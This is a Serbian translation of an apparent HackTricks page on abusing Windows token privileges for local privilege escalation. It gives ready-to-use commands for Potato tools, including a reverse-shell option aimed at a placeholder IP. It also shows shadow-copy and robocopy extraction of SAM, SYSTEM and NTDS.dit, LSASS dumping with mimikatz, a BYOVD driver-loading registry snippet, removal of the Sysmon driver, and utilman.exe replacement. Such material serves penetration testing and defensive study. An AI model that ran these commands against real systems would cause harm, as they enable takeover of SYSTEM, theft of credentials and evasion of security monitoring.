# <span class="translation-source-anchor" id="abusing-tokens"></span>Zloupotreba tokena

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Tokeni

Ako **ne znate šta su Windows pristupni tokeni** , pročitajte ovu stranicu pre nego što nastavite:


{{#ref}}
access-tokens.md
{{#endref}}

**Možda ćete moći da eskalirate privilegije zloupotrebom tokena koje već posedujete.**

### SeImpersonatePrivilege

Ova privilegija omogućava procesu da se predstavi kao drugi korisnik (ali ne i da kreira token) kada može da dobije rukohvat do tog tokena. Privilegovani token može da se pribavi od Windows servisa (DCOM) tako što se navede da obavi NTLM autentifikaciju prema eksploitu, čime se zatim omogućava izvršavanje procesa sa SYSTEM privilegijama.<sup>[[2]](#references)</sup> Ovaj mehanizam može da se iskoristi pomoću alata kao što su [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (za koji je potrebno da WinRM bude onemogućen), [SweetPotato](https://github.com/CCob/SweetPotato) i [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Veb-aplikacija dostupna samo preko loopback interfejsa može predstavljati zaseban trag za prinudu ako lokalni korisnik može da pristupi autentifikovanoj krajnjoj tački koja upućuje zahtev ka URL-u koji je odabrao pozivalac, pod identitetom sa višim privilegijama. Proverite autorizaciju krajnje tačke i ograničenja URL-ova, stvarni identitet odlaznog klijenta i njegovo ponašanje pri autentifikaciji, kao i da li taj klijent može da pristupi slušaču kojim upravlja korisnik sa nižim privilegijama. Samo omogućena privilegija `SeImpersonatePrivilege`, IIS slušač ili parametar za preuzimanje URL-a ne dokazuju postojanje privilegovanog tokena niti putanje za eskalaciju. Ovu proveru obavljajte pasivno; nemojte slati zahteve za prinudu tokom enumeracije. Pogledajte Microsoftovu dokumentaciju o [predstavljanju klijenta](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) i [identitetu IIS skupa aplikacija](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Napomene za savremene operatere:

- **JuicyPotato je zastareo**: na Windows 10 1809+/Server 2019+ prednost dajte alatima **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, ili **PrintSpoofer** , u zavisnosti od toga koja je RPC/COM površina i dalje dostupna.
- Ako ste kompromitovali servis koji radi kao **`LOCAL SERVICE`** ili **`NETWORK SERVICE`** , a `whoami /priv` prikazuje **filtrirani token** bez privilegija `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, najpre povratite **podrazumevani skup privilegija** naloga (na primer pomoću alata **FullPowers**), a zatim ponovo isprobajte Potato alate.<sup>[[3]](#references)</sup>
- Neki noviji ogranci su praktičniji za operatere od originalnih alata. Na primer, **SigmaPotato** dodaje refleksiju i izvršavanje u memoriji, kao i kompatibilnost sa savremenim verzijama Windowsa, dok **PrintNotifyPotato** zloupotrebljava COM servis PrintNotify i često je koristan kada je klasična putanja preko Spooler-a onemogućena.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Veoma je slična privilegiji **SeImpersonatePrivilege** i koristiće **isti metod** za pribavljanje privilegovanog tokena.\
Zatim, ova privilegija omogućava **dodeljivanje primarnog tokena** novom ili suspendovanom procesu. Pomoću privilegovanog tokena za predstavljanje možete izvesti primarni token (DuplicateTokenEx).\
Помоћу токена можете да креирате **нови процес** помоћу функције „CreateProcessAsUser“ или да покренете суспендован процес и **поставите токен** (уопштено, не можете да измените примарни токен покренутог процеса).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Ако сте омогућили овај токен, можете да употребите **KERB_S4U_LOGON** да бисте добили **токен за имперсонацију** било ког другог корисника без познавања акредитива, да **додате произвољну групу** (администраторе) у токен, поставите **ниво интегритета** токена на „**средњи**“ и доделите тај токен **тренутној нити** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Ова привилегија омогућава систему да **одобри приступ за читање** било којој датотеци (ограничено на операције читања). Користи се за **читање хешева лозинки локалних администраторских** налога из регистра, након чега се алати попут „**psexec**“ или „**wmiexec**“ могу користити са хешом (техника Pass-the-Hash). Међутим, ова техника не функционише у два случаја: када је налог локалног администратора онемогућен или када је постављена смерница која уклања административна овлашћења локалним администраторима који се повезују удаљено.<sup>[[2]](#references)</sup>\
У пракси, најпоузданији уграђени поступак је обично **VSS + `robocopy /b`**: направите/изложите сенчану копију, а затим копирајте `SAM`/`SYSTEM` или `NTDS.dit` у **режиму прављења резервних копија**, чиме се заобилазе ACL-ови датотека.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Ову **привилегију можете злоупотребити** помоћу:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- пратећи **IppSec** на [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Или, као што је објашњено у одељку **повећање привилегија помоћу Backup Operators** :


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Ова привилегија омогућава **приступ за писање** било којој системској датотеци, без обзира на њену листу за контролу приступа (ACL). Она отвара бројне могућности за повећање привилегија, укључујући могућност да **мењате услуге**, изводите DLL отмицу и подешавате **отклањиваче грешака** путем опција извршавања слика, као и разне друге технике.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege је моћна привилегија, нарочито корисна када корисник може да имперсонира токене, али и када нема SeImpersonatePrivilege. Ова могућност зависи од способности имперсонације токена који представља истог корисника и чији ниво интегритета није виши од нивоа интегритета тренутног процеса.<sup>[[2]](#references)</sup>

**Кључне тачке:**

- **Имперсонација без SeImpersonatePrivilege:** Могуће је искористити SeCreateTokenPrivilege за повећање привилегија (EoP) имперсонацијом токена под одређеним условима.
- **Услови за имперсонацију токена:** За успешну имперсонацију, циљни токен мора да припада истом кориснику и да има ниво интегритета који је нижи или једнак нивоу интегритета процеса који покушава да изврши имперсонацију.
- **Креирање и измена токена за имперсонацију:** Корисници могу да креирају токен за имперсонацију и да га прошире додавањем SID-а (идентификатора безбедности) привилеговане групе.

### SeLoadDriverPrivilege

Ова привилегија омогућава процесу да **учитава и уклања управљачке програме уређаја** креирањем уноса у регистру са одређеним вредностима `ImagePath` и `Type`. Pošto je direktan pristup za upis u `HKLM` (HKEY_LOCAL_MACHINE) ograničen, umesto njega se može koristiti `HKCU` (HKEY_CURRENT_USER). Međutim, potreban je određeni put kako bi kernel prepoznao unos u `HKCU` kao konfiguraciju upravljačkog programa.<sup>[[2]](#references)</sup>

Savremena ofanzivna upotreba obično podrazumeva **BYOVD** (donesite sopstveni ranjivi upravljački program): učitajte **potpisan, ali ranjiv** upravljački program jezgra, a zatim koristite njegove IOCTL-ove da biste onemogućili zaštite ili ostvarili izvršavanje koda u jezgru. Imajte na umu da na novijim verzijama Windows 11/Server sistema **Microsoftova lista blokiranih ranjivih upravljačkih programa** i/ili **HVCI/Integritet memorije** često onemogućavaju starije javno poznate lance napada, pa primeri poput klasičnog `szkg64.sys` više nisu pouzdani u svim slučajevima.

Ovaj put je `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, gde je `<RID>` relativni identifikator trenutnog korisnika. U okviru `HKCU` treba kreirati ceo ovaj put i postaviti dve vrednosti:<sup>[[2]](#references)</sup>

- `ImagePath`, putanja do binarne datoteke koja će se izvršiti
- `Type`, čija je vrednost `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Koraci:**

1. Zbog ograničenog pristupa za upis koristite `HKCU` umesto `HKLM`.
2. Kreirajte putanju `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` u okviru `HKCU`, gde `<RID>` predstavlja relativni identifikator trenutnog korisnika.
3. Postavite `ImagePath` na putanju do binarne datoteke koja će se izvršiti.
4. Podesite `Type` na `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Više načina zloupotrebe ove privilegije na stranici [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Ovo je slično privilegiji **SeRestorePrivilege**. Njena osnovna funkcija omogućava procesu da **preuzme vlasništvo nad objektom**, zaobilazeći potrebu za izričitom diskrecionom dozvolom za pristup tako što obezbeđuje prava pristupa WRITE_OWNER. Postupak prvo podrazumeva preuzimanje vlasništva nad željenim ključem registratora radi upisa, a zatim izmenu DACL-a kako bi se omogućio upis.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Ova privilegija omogućava **otklanjanje grešaka u drugim procesima**, uključujući čitanje i upisivanje u njihovu memoriju. Uz ovu privilegiju mogu se primeniti različite strategije ubacivanja u memoriju, koje mogu zaobići većinu antivirusnih rešenja i rešenja za sprečavanje upada na računar.<sup>[[2]](#references)</sup>

U savremenim verzijama Windowsa imajte na umu da je `SeDebugPrivilege` obično dovoljna za otvaranje **nezaštićenih SYSTEM procesa** i umnožavanje njihovih tokena, ali **ne** garantuje da možete pristupiti procesu **LSASS**. Ako je omogućena opcija **RunAsPPL / LSA Protection** , nezaštićeni procesi ne mogu da čitaju podatke iz procesa LSASS niti da ubacuju kod u njega, čak ni kada je prisutna privilegija `SeDebugPrivilege`. U tom slučaju ukradite token iz nekog drugog SYSTEM procesa koji nije zaštićen PPL-om ili upotrebite PPL zaobilaženje/BYOVD, umesto da pretpostavite da će `procdump` raditi. Primer potpunog kopiranja tokena pomoću privilegija `SeDebugPrivilege` + `SeImpersonatePrivilege` potražite na [ovoj stranici](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Izbacivanje memorije

Možete koristiti alatku [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) iz paketa [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) da biste **uhvatili sadržaj memorije procesa**. Конкретно, ово се може односити на процес **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** , који је одговоран за чување корисничких акредитива након што се корисник успешно пријави на систем.

Затим можете да учитате овај испис у mimikatz да бисте добили лозинке:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Можда постоји раније сачуван, читљив испис LSASS-а, чак и ако тренутни налог нема дозволу за снимање активног заштићеног процеса. Датотеку исписа или архиву сличног назива третирајте само као траг: проверите приступ и садржај, а затим процените да ли су пронађени акредитиви још важећи и да ли омогућавају приступ са вишим привилегијама. Сам назив датотеке не доказује да архива садржи испис нити да се акредитиви могу поново користити.

#### RCE

Ако желите да добијете `NT SYSTEM` љуску, можете да употребите:

- [**SeDebugPrivilege-Exploit (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegePoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (PowerShell skripta)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Ово право (обављање задатака одржавања волумена) може да омогући привилеговане операције над волуменом, али само по себи не гарантује приступ читљивом дескриптору сировог волумена нити произвољан приступ датотекама. И даље су важни ACL-ови уређаја, стање токена, верзија Windows-а и тражена операција. Дозвољена операција управљања волуменом може уместо тога да измени ACL-ове система датотека; то је операција која мења стање и потенцијално обухвата цео волумен. На хосту CA, злоупотреба сертификата такође захтева приступ употребљивом материјалу приватног кључа, а за датотеке заштићене системом EFS и даље је потребан овлашћени кључ за дешифровање или опоравак. Погледајте детаљне предуслове у наставку.<sup>[[5]](#references)</sup>

Погледајте детаљне технике и мере ублажавања:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Проверите привилегије

```
whoami /priv
```

**Токени приказани као Disabled** обично могу да се омогуће, тако да често можете да злоупотребите и привилегије _Enabled_ и _Disabled_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Омогућите све токене

Ако имате онемогућене привилегије, можете да употребите скрипту [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) да бисте омогућили све токене:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Или **скрипту** уграђену у ову [**објаву**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/).

## <span class="translation-source-anchor" id="table"></span>Табела

Пуни преглед привилегија токена на [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin), у наставку је дат само сажетак директних начина за искоришћавање привилегије ради добијања администраторске сесије или читања осетљивих датотека.<sup>[[1]](#references)</sup>

| Привилегија                  | Утицај      | Alat                    | Путања извршавања                                                                                                                                                                                                                                                                                                                                     | Napomene                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Администратор**_ | Алат треће стране          | _„Ово би кориснику омогућило да се лажно представи помоћу токена и ескалира привилегије до нивоа NT система користећи алате као што су potato.exe, rottenpotato.exe и juicypotato.exe“_                                                                                                                                                                                                      | Хвала [Aurélien Chalot](https://twitter.com/Defte_) на ажурирању. Ускоро ћу покушати да то преформулишем у облику упутства.                                                                                                                                                                                         |
| **`SeBackup`**             | **Претња**  | _**Уграђене команде**_ | Читајте осетљиве датотеке помоћу `robocopy /b` или наменских помоћних алата за копирање који подржавају SeBackup.                                                                                                                                                                                                                                                                 | <p>- Одлично за `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` и понекад `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` је згодан, али наменски SeBackup cmdlet-и/API-ји често су флексибилнији за закључане или отворене датотеке.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Администратор**_ | Алат треће стране          | Направите произвољан токен, укључујући права локалног администратора, помоћу `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Администратор**_ | **PowerShell**          | Дуплирајте SYSTEM токен који није **PPL** или извуците меморију из незаштићеног процеса.                                                                                                                                                                                                                                                                 | <p>Извлачење LSASS-а је обично блокирано ако је омогућен RunAsPPL/LSA Protection.</p><p>Скрипта је доступна на [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Администратор**_ | Алат треће стране          | Користите **породицу Potato** / лажно представљање преко именоване цеви да бисте покренули SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` итд.).                                                                                                                                                                                    | <p>Najpraktičnije je koristiti servisne naloge kao što su IIS APPPOOL, MSSQL, planirani zadaci ili bilo koji kontekst koji već poseduje `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Administrator**_ | Alat treće strane          | <p>1. Učitajte potpisani, ali ranjivi upravljački program jezgra (BYOVD)<br>2. Koristite IOCTL-ove upravljačkog programa da biste dobili pristup za čitanje/pisanje jezgra, onemogućili bezbednosne alate ili podigli privilegije do nivoa SYSTEM<br><br>Alternativno, privilegija se može koristiti za uklanjanje upravljačkih programa povezanih sa bezbednošću pomoću ugrađene komande `fltMC`, npr. `fltMC sysmondrv`</p>                     | <p>Stariji javno dostupni upravljački programi, kao što je `szkg64.sys`, sve češće se blokiraju u savremenom operativnom sistemu Windows putem liste blokiranih ranjivih upravljačkih programa / HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Administrator**_ | **PowerShell**          | <p>1. Pokrenite PowerShell/ISE dok je prisutna privilegija SeRestore.<br>2. Omogućite privilegiju pomoću <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Preimenujte utilman.exe u utilman.old<br>4. Preimenujte cmd.exe u utilman.exe<br>5. Zaključajte konzolu i pritisnite Win+U</p> | <p>Neki antivirusni softver može otkriti napad.</p><p>Alternativni metod se oslanja na zamenu binarnih datoteka servisa koje se nalaze u fascikli „Program Files“ korišćenjem iste privilegije</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Administrator**_ | _**Ugrađene komande**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Preimenujte cmd.exe u utilman.exe<br>4. Zaključajte konzolu i pritisnite Win+U</p>                                                                                                                                       | <p>Neki antivirusni softver može otkriti napad.</p><p>Alternativni metod se oslanja na zamenu binarnih datoteka servisa koje se nalaze u fascikli „Program Files“ korišćenjem iste privilegije.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Administrator**_ | Alat treće strane          | <p>Manipulišite tokenima da biste obuhvatili lokalna administratorska prava. Možda je potrebna privilegija SeImpersonate.</p><p>Potrebno je proveriti.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [gtworek/Priv2Admin - putevi eksploatacije od Windows privilegija do administratorskih prava](https://github.com/gtworek/Priv2Admin)
- [2] [Zloupotreba privilegija tokena za LPE](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Vratite mi moje privilegije! molim?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` režim rezervnog kopiranja zaobilazi provere ACL dozvola za datoteke/fascikle)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Obavljanje zadataka održavanja volumena (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → izvlačenje CA ključa → Zlatni sertifikat)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
